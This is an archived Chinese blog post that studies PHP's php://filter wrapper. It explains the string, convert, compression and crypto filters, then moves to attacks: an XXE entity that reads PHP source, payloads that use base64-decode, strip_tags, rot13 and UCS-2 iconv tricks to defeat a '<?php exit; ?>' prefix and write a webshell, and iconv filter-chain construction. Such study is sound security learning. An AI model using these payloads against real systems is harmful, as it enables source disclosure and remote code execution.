---
title: php-filter学习
author: piiick
blog_name: piiick的博客
blog_url: https://piiick.github.io/
source_url: https://piiick.github.io/2024/07/27/php-filter%E5%AD%A6%E4%B9%A0
published_at: '2024-07-26'
archived_at: '2026-12-29'
category: 99-uncategorized
tags: []
summary: 本来是想单独对php-filter chain的convert.iconv 字符转换研究的，但是突然翻到p神文章和其他文章，故想进一步学习一下。 参考：php://filter过滤器学习记录 | tyskillのBlog 参考：谈一谈php://filter的妙用
  | 离别歌 (leavesongs.com) 参考:F...
license: 版权归原作者所有
content_hash: sha256:d9d51e6162d1da1d580b14abcd6259154a59d4b125d55f4d4a367ec97b101349
---

> **原文标题**：php-filter学习
> **作者 / 博客**：piiick（[piiick的博客](https://piiick.github.io/)）
> **原文链接**：<https://piiick.github.io/2024/07/27/php-filter%E5%AD%A6%E4%B9%A0>
> **发布日期**：2024-07-26 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

本来是想单独对php-filter chain的convert.iconv 字符转换研究的，但是突然翻到p神文章和其他文章，故想进一步学习一下。

参考：[php://filter过滤器学习记录 | tyskillのBlog](https://tyskill.github.io/posts/php_filter_%E8%BF%87%E6%BB%A4%E5%99%A8/#contents:trick)

参考：[谈一谈php://filter的妙用 | 离别歌 (leavesongs.com)](https://www.leavesongs.com/PENETRATION/php-filter-magic.html)

参考:[FilterChain攻击解析及利用](https://boogipop.com/2023/03/02/FilterChain%E6%94%BB%E5%87%BB%E8%A7%A3%E6%9E%90%E5%8F%8A%E5%88%A9%E7%94%A8/)

`php://filter` 是一种元封装器， 设计用于数据流打开时的[筛选过滤](http://filters.html/)应用。 这对于一体式（all-in-one）的文件函数非常有用，类似 [readfile()](http://function.readfile.html/)、 [file()](http://function.file.html/) 和 [file_get_contents()](http://function.file-get-contents.html/)， 在数据流内容读取之前没有机会应用其他过滤器。

---

### 对`php://filter`的过滤器的作用的理解：

#### 参数

| 名称 | 描述 |
| --- | --- |
| resource=<要过滤的数据流> | 这个参数是必须的。它指定了你要筛选过滤的数据流。 |
| read=<读链的筛选列表> | 该参数可选。可以设定一个或多个过滤器名称，以管道符（` |
| write=<写链的筛选列表> | 该参数可选。可以设定一个或多个过滤器名称，以管道符（` |
| <；两个链的筛选列表> | 任何没有以 `read=` 或 `write=` 作前缀 的筛选器列表会视情况应用于读或写链。 |

#### 过滤器

```txt
# 字符串过滤器
string.rot13       //rot13转换
string.toupper     //将字符大写
string.tolower     //将字符小写
string.strip_tags  //去除空字符、HTML和PHP标记后的结果

# 转换过滤器
convert.base64-encode       //base64编码
convert.base64-decode       //base64解码
convert.quoted-printable-encode //quoted-printable编码
convert.quoted-printable-decode //quoted-printable解码
convert.iconv                   //实现任意两种编码之间的转换

# 压缩过滤器
zlib.deflate       //压缩过滤器
zlib.inflate       //解压过滤器
bzip2.compress     //压缩过滤器
bzip2.decompress   //解压过滤器

# 加密过滤器
mcrypt.*    //加密过滤器
mdecrypt.*  //解密过滤器
```

#### 字符串过滤器

##### string.rot13

（自 PHP 4.3.0 起）对字符进行简单的单表替换，将字母表的后13位字母替换前面的13位字母，遇到其他的字符直接跳过。

##### string.toupper、string.tolower

（自 PHP 5.0.0 起）字符串大小写转换

##### string.strip_tags

string.strip_tags返回给定的字符串 str 去除空字符、HTML 和 PHP 标记后的结果。**本特性已自 PHP 7.3.0 起废弃**。

> 注意：HTML标签和 PHP 标签`<?代码?>`也会被去除。这里是硬编码处理的，所以无法通过 allowable_tags 参数进行改变。

#### 转换过滤器

##### convert.base64-encode

对给定字符串进行base64编码

##### convert.base64-decode

对给定base64编码内容解码

> 注意：
>
> 1、base64解码时是4bytes一组，因此将目标字符解码成乱码时需手动添加字符凑够4的倍数
>
> 2、`convert.base64-decode`过滤器读文件时会将一些非base64字符给过滤掉后再进行`decode`，和一些过滤器组合可以用来删除文件内容

##### convert.quoted-printable-encode

将 8-bit 字符串转换成 quoted-printable 字符串

> 8-bit字符串：10000000~~11111111，即ASCII值在128~~255之间的字符串
>
> quoted-printable 字符串：`=十六进制形式`，如=42为B

##### convert.quoted-printable-decode

将 quoted-printable 字符串转换为 8-bit 字符串

> 注意：可以转化从=00到=FF，即ASCII值从0~255之间的字符串

##### convert.iconv

字符串按要求的字符编码来转换

使用格式：`convert.iconv.当前编码.目标编码`

支持的[编码方式](https://www.php.net/manual/en/mbstring.supported-encodings.php)

> * 表示该编码也可以在正则表达式中使用。 ** 表示该编码自 **PHP** 5.4.0 始可用。

#### 压缩过滤器

##### zlib.deflate压缩、zlib.inflate解压

> 自 PHP 5.1.0 起，在激活 [zlib](https://www.php.net/manual/zh/ref.zlib.php)的前提下可用。也可以通过安装来自 [» PECL](https://pecl.php.net/)的 [» zlib_filter](https://pecl.php.net/package/zlib_filter)包作为一个后门在 `5.0.x`版中使用。此过滤器在 PHP 4 中 *不可用*。

相对于[压缩封装协议](https://www.php.net/manual/zh/wrappers.compression.php)可以在本地文件系统中 创建 gzip 和 bz2 兼容文件，但不可以在网络的流中提供通用压缩的意思，也不可以将一个非压缩的流转换成一个压缩流。**压缩过滤器`zlib.\*`可以在任何时候应用于任何流资源**。

> **注意**: 压缩过滤器不产生命令行工具如 `gzip`的头和尾信息。只是压缩和解压数据流中的有效载荷部分。

##### bzip2.compress、bzip2.decompress

> 自PHP 5.1.0 起，在激活 [bz2](https://www.php.net/manual/zh/ref.bzip2.php)支持的前提下可用。也可以通过安装来自 [» PECL](https://pecl.php.net/)的 [» bz2_filter](https://pecl.php.net/package/bz2_filter)包作为一个后门在 `5.0.x`版中使用。此过滤器在 PHP 4 中不可用。

工作方式与上面相同

#### 加密过滤器

##### mcrypt.*、mdecrypt.*

`mcrypt.*`和 `mdecrypt.*`使用 libmcrypt 提供了对称的加密和解密。这两组过滤器都支持 [mcrypt 扩展库](https://www.php.net/manual/zh/ref.mcrypt.php)中相同的算法，格式为 `mcrypt.ciphername`，其中 `ciphername`是密码的名字，将被传递给 [mcrypt_module_open()](https://www.php.net/manual/zh/function.mcrypt-module-open.php)。

过滤器参数

| 参数 | 是否必须 | 默认值 | 取值举例 |
| --- | --- | --- | --- |
| mode | 可选 | cbc | cbc, cfb, ecb, nofb, ofb, stream |
| algorithms_dir | 可选 | ini_get(‘mcrypt.algorithms_dir’) | algorithms 模块的目录 |
| modes_dir | 可选 | ini_get(‘mcrypt.modes_dir’) | modes 模块的目录 |
| iv | 必须 | N/A | 典型为 8，16 或 32 字节的二进制数据。根据密码而定 |
| key | 必须 | N/A | 典型为 8，16 或 32 字节的二进制数据。根据密码而定 |

---

### `php://filter`在XXE中的应用：

php://filter经常出现在XXE漏洞中，因为XXE漏洞的特殊性，我们在读取HTML、PHP等文件时可能会抛出此类错误`parser error : StartTag: invalid element name`。因为PHP是基于标签的脚本语言：`<?php ?>`,这个语法也与XML相符合，所以在解析XML的时候会被误认为是XML，其中的内容（如特殊字符）又有可能和标准XML冲突，所以导致出错。

所以，为了读取包含有敏感信息的PHP等源文件，我们就要先将”可能引发冲突的PHP代码”编码一遍，用到php://filter。

php://filter是PHP语言中特有的协议流，作用是作为一个”中间流”来处理其他流。比如，我们可以将如下一行代码将POST内容转换成base-64编码并输出：

`readfile("php://filter/read=convert.base64-encode/resource=php://input");`

![](./images/01.webp)

所以，在XXE中，我们也可以将PHP等容易引发冲突的文件流用php://filter协议流处理一遍，这样就能有效规避特殊字符造成混乱。

我们可以使用的是`php://filter/read=convert.base64-encode/resource=./xxe.php`

```xml
<?xml version="1.0" encoding="utf-8"?>
<!DOCTYPE note [
<!ELEMENT root ANY>
<!ENTITY xxe SYSTEM "php://filter/read=convert.base64-encode/resource=./xxe.php">
]>
<root>
<methodname>&xxe;</methodname>
</root>
```

---

### 利用php://filter绕过die或exit

#### 利用base64_decode特性

```php
<?php
$content = '<?php exit; ?>';
$content .= $_POST['txt'];
file_put_contents($_POST['filename'], $content);
```

`$content`在开头增加了exit过程，导致即使我们成功写入一句话，也执行不了。

但是这里的`$_POST['filename']`是可控制协议的，我们即可使用php://filter流的base64-decode方法，将`$content`解码，利用php base_decode函数特性去除”死亡exit”。

在base64编码中只包含64个可打印字符，而PHP在解码base64时，遇到不在其中的字符时，将会跳过这些字符，仅将合法字符组成一个新的字符串进行解码。

所以，一个正常的base64_decode实际上可以理解为如下两个步骤:

```php
<?php
$_GET['txt']=preg_replace('|[^a-z0-9A-Z+/]|s','',$_GET['txt']);
base64_decode($_GET['txt']);
```

所以，当`$content`被加上了`<?php exit; ?>`以后，我们可以使用php://filter/write=convert.base64-decode来首先对其解码。在解码过程中，字符<、?、;、>、空格等一共有7个字符不符合base64编码的字符范围将被忽略，所以最终被解码的字符仅有”phpexit”和我们传入的其他字符。

“phpexit”一共7个字符，因为base64算法解码时是4个byte一组，所有给他增加一个”a”一共8个字符。”phpexita”被正常解码，而后面我们传入的webshell的base64内容也被正常解码。结果就是`<?php exit; ?>`没有了

此处我用POST传参没反应，故改为GET

```php
<?php
highlight_file(__FILE__);
$content = '<?php exit; ?>';
$content .= $_GET['txt'];
file_put_contents($_GET['filename'], $content);
```

payload为:

```txt
filename=php://filter/write=convert.base64-decode/resource=shell.php&txt=aPD9waHAgcGhwaW5mbygpOyA/Pg==
```

结果：

![](./images/02.webp)

![](./images/03.webp)

#### 利用字符串操作方法

除了直接使用base64特性的方法以外，我们还可以使用`strip_tags`函数去除`<?php exit; ?>`，php://filter也是支持这个方法的。

使用`php://filter/read=string.strip_tags/resource=php://input`

在文件中写入`echo readfile('php://filter/read=string.strip_tags/resource=php://input');`可以查看效果：

![](./images/04.webp)

可以看到`<?php exit; ?>`被去除掉了，但是如果我们想写一个webshell同样会被去除。

还好php://filter允许使用多个过滤器，我们可以先将webshell用base64编码。在调用完成strip_tags后再进行base64-decode。”死亡exit”在第一步被去除，webshell在第二步被还原。

![](./images/05.webp)

![](./images/06.webp)

#### 利用rot13编码

在不开起short_open_tag的情况下，可以实现

对webshell进行rot13编码[ROT13加密/解密](https://lzltool.cn/Tools/Rot13)

![](./images/07.webp)

写入webshell

![](./images/08.webp)

查看shell111.php

![](./images/09.webp)

注意：只有在短标签未开起情况下`<?cuc rkvg; ?>`才不会被识别为php。

#### 利用convert.iconv.*

`<?php exit();`字符一共13位

```ruby
# usc-2: 对目标字符串进行2位一反转
?filename=php://filter/convert.iconv.UCS-2LE.UCS-2BE/resource=shel3.php&txt=?<hp phpipfn(o;)
# usc-4: 对目标字符串进行4位一反转
?filename=php://filter/convert.iconv.UCS-2LE.UCS-2BE/resource=shell3.php&txt=?<hp phpipfn(o;)
```

写入

![](./images/10.webp)

查看

![](./images/11.webp)

---

### filter chain构造与convert.iconv 字符转换

通过`iconv -l`可以查看本地的iconv编码：

![](./images/12.webp)

这里我们以原理核心 `convert.iconv`的`CSISO2022KR`为例子

#### 特性一(去除不可见字符)

```php
<?php
$content1=file_get_contents('php://filter/convert.iconv.UTF8.CSISO2022KR/resource=data://,bbb');
$content2=file_get_contents('php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-decode/resource=data://,bbb');
$content3=file_get_contents('php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-decode|convert.base64-encode/resource=data://,bbb');
var_dump($content1);
var_dump(bin2hex($content1));
echo "=========================================="."\n";
var_dump($content2);
var_dump(bin2hex($content2));
echo "=========================================="."\n";
var_dump($content3);
var_dump(bin2hex($content3));
?>
```

运行结果:

![](./images/13.webp)

经过从`UTF-8->CSISO2022KR`后，bbb变成七个字节，但是只显示了三个b，因为剩下还有几个不可见字符，我们把下面的十六进制转换为文本[16进制转换](https://www.sojson.com/hexadecimal.html)

![](./images/14.webp)

可以看到输出的是`$)Cbbb`。

但是由于base-64的特性，将这串字符base-64解码后，`$)`作为无效字符将会被删掉，解码得到的’ ��’就是由Cbbb解码得到的，证明`$)`确实被删除。

![](./images/15.webp)

我们再对解码后的字符串用base-64加密后则会得到`Cbbb`

利用特性一，我们可以构造一个字母C并且拼接到bbb之前。

#### 特性二(连续可连接性)

```php
<?php
$content1=file_get_contents("php://filter/convert.iconv.ISO88597.UTF16|convert.iconv.RK1048.UCS-4LE|convert.iconv.UTF32.CP1167|convert.iconv.CP9066.CSUCS4/resource=data://,bbb");
$content2=file_get_contents('php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-decode|convert.base64-encode/resource=data://,bbb');
$content3=file_get_contents('php://filter/convert.iconv.UTF8.CSISO2022KR|convert.iconv.ISO88597.UTF16|convert.iconv.RK1048.UCS-4LE|convert.iconv.UTF32.CP1167|convert.iconv.CP9066.CSUCS4|convert.base64-decode|convert.base64-encode/resource=data://,bbb');
var_dump($content1);
var_dump(bin2hex($content1));
echo "=========================================="."\n";
var_dump($content2);
var_dump(bin2hex($content2));
echo "=========================================="."\n";
var_dump($content3);
var_dump(bin2hex($content3));
?>
```

输出结果：

![](./images/16.webp)

在`$content1`中构造出了字符`1`，`$content2`是我们`特性一`中构造的字符`C`，第三条输出`$content3`结果是在第二条结果的过滤器基础上加上了第一条的过滤器，得出的结果就是构造出的`"1"`在第一位，然后其他的往后推移了一位，这样就把构造出的`1`和`C`连接在了一起，如果我们能构造26个字母和所有数字，就可以通过filterchain构造任意语句。

但是如果想要一个一个构造，效率太低，这里有一个php filter chain的脚本可以高效构造字符串。

[filter_chain_generator (github.com)](https://github.com/synacktiv/php_filter_chain_generator)

构造语法`python3 php_filter_chain_generator.py --chain '<?php phpinfo(); ?> '`

![](./images/17.webp)

其中，`php://temp`流会创建一个临时文件，用来存写数据。具体获得这个文件名用`sys_get_temp_dir()`函数，它默认的内容为空

打开py脚本可以看到每个字符对应的编码

![](./images/18.webp)

生成php filter chain的函数

![](./images/19.webp)
